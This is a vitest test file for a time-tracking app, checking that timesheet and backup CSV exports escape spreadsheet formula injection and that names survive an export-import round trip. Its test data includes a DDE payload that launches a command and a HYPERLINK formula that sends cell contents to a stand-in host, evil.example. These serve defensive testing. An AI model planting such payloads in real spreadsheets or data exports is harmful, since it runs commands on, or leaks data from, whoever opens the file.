// CSV formula injection (CWE-1236): names written by a member, an AI agent or an import
// must not run as formulas when the owner opens the timesheet or backup CSV in a
// spreadsheet. The `'` prefix must survive an export -> import round trip unchanged.
import { describe, expect, it } from "vitest";
import { csvCell, fromCsvCell } from "../worker/lib/csv.ts";
import { parseCsv } from "../worker/routes/backup.ts";
import { api, ok, register } from "./helpers.ts";

const NASTY = {
  client: "@SUM(1+1)",
  board: "+cmd|' /C calc'!A0",
  column: "-2+3",
  task: '=HYPERLINK("https://evil.example/?"&A1,"Open")',
};
// Splits into its own cell in Excel with a `;` list separator unless quoted.
const SEMICOLON = "x;=1+1;";

describe("csvCell", () => {
  it.each([
    ["=1+1", `"'=1+1"`],
    ["+1", `"'+1"`],
    ["-1", `"'-1"`],
    ["@x", `"'@x"`],
    ["\tx", `"'\tx"`],
    [" =1", `"' =1"`],
    ["\n=1", `"'\n=1"`],
    ["＝1+1", `"'＝1+1"`],
    ["'=x", `"''=x"`],
    ["plain", '"plain"'],
    ["a,b", '"a,b"'],
    ["x;=1+1;", '"x;=1+1;"'],
    ['=a"b', `"'=a""b"`],
    ["it's", `"it's"`],
  ])("%j -> %j and back", (value, cell) => {
    expect(csvCell(value)).toBe(cell);
    expect(fromCsvCell(parseCsv(`${csvCell(value)}\n`)[0][0])).toBe(value);
  });
});

describe("CSV exports", () => {
  it("neutralise formulas in the timesheet and the backup, and the backup imports back unchanged", async () => {
    const owner = await register("csv-injection@example.test");
    const client = await ok("/api/clients", {
      method: "POST",
      as: owner,
      body: { name: NASTY.client, rate_minor: 5000, currency: "EUR" },
    });
    const board = await ok("/api/boards", {
      method: "POST",
      as: owner,
      body: { name: NASTY.board, client_id: client.client.id },
    });
    const column = await ok("/api/columns", {
      method: "POST",
      as: owner,
      body: { board_id: board.board.id, name: NASTY.column },
    });
    const task = await ok("/api/tasks", {
      method: "POST",
      as: owner,
      body: { column_id: column.column.id, title: NASTY.task },
    });
    await ok(`/api/tasks/${task.task.id}/time-entries`, {
      method: "POST",
      as: owner,
      body: { started_at: "2026-11-02T09:00:00.000Z", ended_at: "2026-11-02T10:30:00.000Z" },
    });
    const semi = await ok("/api/tasks", {
      method: "POST",
      as: owner,
      body: { column_id: column.column.id, title: SEMICOLON },
    });
    await ok(`/api/tasks/${semi.task.id}/time-entries`, {
      method: "POST",
      as: owner,
      body: { started_at: "2026-11-03T09:00:00.000Z", ended_at: "2026-11-03T10:00:00.000Z" },
    });

    const noCellStartsWithTrigger = (csv: string) => {
      for (const row of parseCsv(csv)) {
        for (const cell of row) expect(cell, `cell ${JSON.stringify(cell)}`).not.toMatch(/^[\s=+\-@＝＋－＠]/);
      }
    };

    const timesheet = await api(
      "/api/timesheet/export?start=2026-11-01&end=2026-11-30",
      { as: owner },
    );
    expect(timesheet.status).toBe(200);
    noCellStartsWithTrigger(timesheet.text);
    expect(timesheet.text).toContain(`"${SEMICOLON}"`);
    const tsRow = parseCsv(timesheet.text).find((r) => r[0] === "2026-11-02")!;
    expect(tsRow.slice(1, 4).map(fromCsvCell)).toEqual([NASTY.client, NASTY.board, NASTY.task]);

    const backup = await api("/api/time-entries/export", { as: owner });
    expect(backup.status).toBe(200);
    noCellStartsWithTrigger(backup.text);
    expect(backup.text).toContain(`"${SEMICOLON}"`);
    const bRow = parseCsv(backup.text).find((r) => fromCsvCell(r[3]) === NASTY.task)!;
    expect(bRow.slice(1, 4).map(fromCsvCell)).toEqual([NASTY.board, NASTY.column, NASTY.task]);

    // Round trip: import the backup into a fresh account; the names come back as written
    // (the column is not: a new board gets the default columns).
    // Without entry_id: keeping an id that another account already holds is a separate
    // issue (see private/security-and-concurrency-plan.md).
    const other = await register("csv-injection-import@example.test");
    const csv = backup.text.replace(/^[^,\n]*,/gm, ",").replace(/^,/, "entry_id,");
    const res = await ok("/api/time-entries/import", { method: "POST", as: other, body: { csv } });
    expect(res.imported).toBe(2);
    const boards = (await ok("/api/boards", { as: other })).boards as { id: string; name: string }[];
    const restored = boards.find((b) => b.name === NASTY.board);
    expect(restored, "board name round-trips").toBeTruthy();
    const full = await ok(`/api/boards/${restored!.id}`, { as: other });
    expect(JSON.stringify(full)).toContain(JSON.stringify(NASTY.task));
    expect(JSON.stringify(full)).toContain(JSON.stringify(SEMICOLON));

    // The timesheet export (with its TOTAL and AMOUNT rows) imports without problems.
    const third = await register("csv-injection-timesheet@example.test");
    const tsImport = await ok("/api/time-entries/import", {
      method: "POST",
      as: third,
      body: { csv: timesheet.text, dry_run: true },
    });
    expect(tsImport.problems ?? []).toEqual([]);
  });
});
